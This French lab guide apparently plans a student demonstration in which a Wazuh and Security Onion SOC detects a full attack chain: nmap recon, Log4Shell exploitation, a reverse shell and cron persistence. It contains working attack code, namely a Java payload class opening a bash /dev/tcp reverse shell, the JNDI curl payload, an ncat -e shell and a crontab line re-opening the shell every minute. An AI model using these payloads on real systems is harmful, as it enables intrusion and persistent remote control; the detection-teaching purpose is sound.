# Démo : chaîne d'attaque complète → reverse shell Linux (détectée par le SOC)

> Lab isolé, machines internes. Toutes les machines sont internes et contrôlées.
> Le but de la démo n'est pas « réussir l'attaque » mais **montrer que le SOC
> (Wazuh côté hôte + Security Onion côté réseau) voit chaque étape**.

## Résumé

| Champ | Valeur |
|---|---|
| Machine attaquante | Kali — **192.168.22.171** |
| Machine victime | Victim-linux — **192.168.22.169** |
| Fil rouge | Recon → Exploitation (Log4Shell) → Reverse shell → Post-exploitation → Persistance |
| Thèse démontrée | Hôte (Wazuh) et réseau (Security Onion) se complètent : chacun couvre l'angle mort de l'autre |

## La chaîne (kill chain)

```
[1] Recon            nmap Kali -> victime                 SO/Suricata : scan de ports
        |
[2] Exploitation     ${jndi:ldap://KALI:1389/Exploit}     Wazuh 100203 (JNDI dans le log)
        |                                                  SO : LDAP sortant victime -> Kali
[3] Exécution        la victime récupère Exploit.class
        |            et lance un reverse shell
        v
[4] Reverse shell    bash -i >& /dev/tcp/KALI/4444         Wazuh : AVEUGLE (point clé)
        |                                                  SO/Suricata : connexion + sens shell
[5] Post-exploit     id ; whoami ; uname -a                SO : ET "id output", "whoami inbound"
        |
[6] Persistance      crontab reverse shell chaque minute   Wazuh 2832 (crontab changed)
```

---

## Prérequis / mise en place (à faire AVANT la démo)

### Sur Kali (attaquant)

```bash
# 1. marshalsec : le serveur LDAP qui redirige la victime vers notre payload
sudo apt install -y maven default-jdk
git clone https://github.com/mbechler/marshalsec /opt/marshalsec
cd /opt/marshalsec && mvn clean package -DskipTests

# 2. Le payload : une classe Java dont le bloc statique ouvre le reverse shell
mkdir -p /opt/demo && cd /opt/demo
cat > Exploit.java <<'EOF'
public class Exploit {
    static {
        try {
            Runtime.getRuntime().exec(new String[]{
                "/bin/bash","-c",
                "bash -i >& /dev/tcp/192.168.22.171/4444 0>&1"
            });
        } catch (Exception e) { e.printStackTrace(); }
    }
}
EOF
javac Exploit.java        # produit Exploit.class
```

### Sur la victime (cible vulnérable)

Il faut une appli vulnérable à Log4Shell. Le plus simple : **Vulhub**.

```bash
cd /opt
git clone https://github.com/vulhub/vulhub
cd vulhub/log4j/CVE-2021-44228
sudo docker compose up -d        # appli vulnérable sur le port 8983
```

> **Point d'attention détection (important)** : l'appli Vulhub tourne dans un
> conteneur Docker, donc ses logs restent dans le conteneur. Pour que la règle
> Wazuh **100203** se déclenche, l'agent Wazuh de la victime doit lire ce log.
> Deux options :
> - ajouter dans `ossec.conf` un `<localfile>` pointant sur le fichier de log
>   du conteneur (`docker inspect <id> | grep LogPath`), **ou**
> - faire logger l'appli dans un fichier de l'hôte surveillé par Wazuh.
> Sans ça, l'étape 2 reste visible **côté réseau (SO)** mais pas côté Wazuh.

---

## Déroulement de la démo (dans l'ordre, fenêtres côte à côte)

Ouvre 3 terminaux sur Kali : **(A)** listener, **(B)** serveur LDAP, **(C)** serveur HTTP + payload + commandes.

### [0] Lancer les 3 écouteurs sur Kali

```bash
# (A) Attrape le reverse shell
nc -lvnp 4444

# (B) Serveur LDAP qui renvoie vers notre classe
cd /opt/marshalsec
java -cp target/marshalsec-0.0.3-SNAPSHOT-all.jar \
     marshalsec.jndi.LDAPRefServer "http://192.168.22.171:8000/#Exploit"

# (C) Sert Exploit.class en HTTP
cd /opt/demo && python3 -m http.server 8000
```

### [1] Recon — on montre qu'on part de zéro

```bash
nmap -sS -sV 192.168.22.169
```
**SOC :** dans Security Onion (Alerts), des signatures de scan apparaissent (ET SCAN / port scan). Première trace réseau.

### [2] Exploitation — on déclenche Log4Shell

```bash
curl 'http://192.168.22.169:8983/api/${jndi:ldap://192.168.22.171:1389/Exploit}'
```
Ce qui se passe : l'appli écrit la chaîne dans son log → log4j l'interprète →
la victime contacte le LDAP de Kali (B) → qui la redirige vers le HTTP (C) →
la victime télécharge et exécute `Exploit.class`.

**SOC :**
- **Wazuh 100203** (niveau 12) : « Log4Shell : charge JNDI dans un log » — si l'agent lit le log de l'appli (voir point d'attention).
- **Security Onion** : connexion **LDAP sortante** 192.168.22.169 → 192.168.22.171:1389 (anormale pour un serveur), puis HTTP vers :8000.

### [3]+[4] Reverse shell obtenu

Le terminal **(A)** passe de « listening » à une invite shell : tu es sur la victime.

```bash
id
whoami
uname -a
```

**SOC — c'est LE moment pédagogique :**
- **Wazuh : rien sur le shell lui-même.** La redirection `bash /dev/tcp` ne crée aucune commande externe → l'audit hôte est aveugle. (C'est ta limite déjà documentée.)
- **Security Onion le rattrape** : la connexion sortante + les signatures sur la **sortie des commandes** : *ET ATTACK_RESPONSE Output of id command*, *ET HUNTING Whoami Inbound On High Port*, *GPL id check returned root*, plus ta règle maison **9000010**.

> **Variante pour montrer que Wazuh PEUT voir un reverse shell** : refais la
> démo avec un outil externe au lieu de `bash /dev/tcp`, par ex. sur la victime
> `ncat 192.168.22.171 4444 -e /bin/bash`. Là **Wazuh 100206** se déclenche en
> plus. Ça illustre pile la différence entre les deux cas.

### [5] Persistance — on s'installe durablement

Depuis le reverse shell (ou en SSH), sur la victime :
```bash
(crontab -l 2>/dev/null; echo "* * * * * bash -i >& /dev/tcp/192.168.22.171/4444 0>&1") | crontab -
```
**SOC : Wazuh 2832** « Crontab entry changed » (règle d'origine, niveau 5). Ta persistance est détectée côté hôte. (Scénario déjà validé le 10/12.)

---

## Récapitulatif détection (tableau pour le rapport / la soutenance)

| Étape | Technique MITRE | Détecté par | Règle |
|---|---|---|---|
| 1. Recon | T1046 | Security Onion (réseau) | ET SCAN / port scan |
| 2. Log4Shell | T1190 | **Wazuh** (hôte) + SO (réseau) | **100203** + LDAP sortant |
| 4. Reverse shell `/dev/tcp` | T1059.004 | **Security Onion uniquement** | 9000010 + ET id/whoami |
| 4bis. Reverse shell par outil | T1059 | **Wazuh** (hôte) | **100206** |
| 5. Post-exploitation | T1033 / T1082 | Security Onion (réseau) | ET ATTACK_RESPONSE |
| 6. Persistance cron | T1053.003 | **Wazuh** (hôte) | **2832** |

**Message à faire passer au prof :** aucune des deux sondes ne voit tout. Wazuh
attrape l'exploitation (Log4Shell) et la persistance (cron), mais est aveugle au
reverse shell `/dev/tcp`. Security Onion attrape tout le trafic réseau mais ne
voit pas une modif de crontab locale. **C'est la combinaison des deux qui donne
une chaîne entièrement couverte.**

---

## Nettoyage (après la démo)

```bash
# Sur la victime
crontab -r ; crontab -l
cd /opt/vulhub/log4j/CVE-2021-44228 && sudo docker compose down

# Sur Kali : Ctrl+C sur les 3 terminaux (nc, LDAP, HTTP)
```
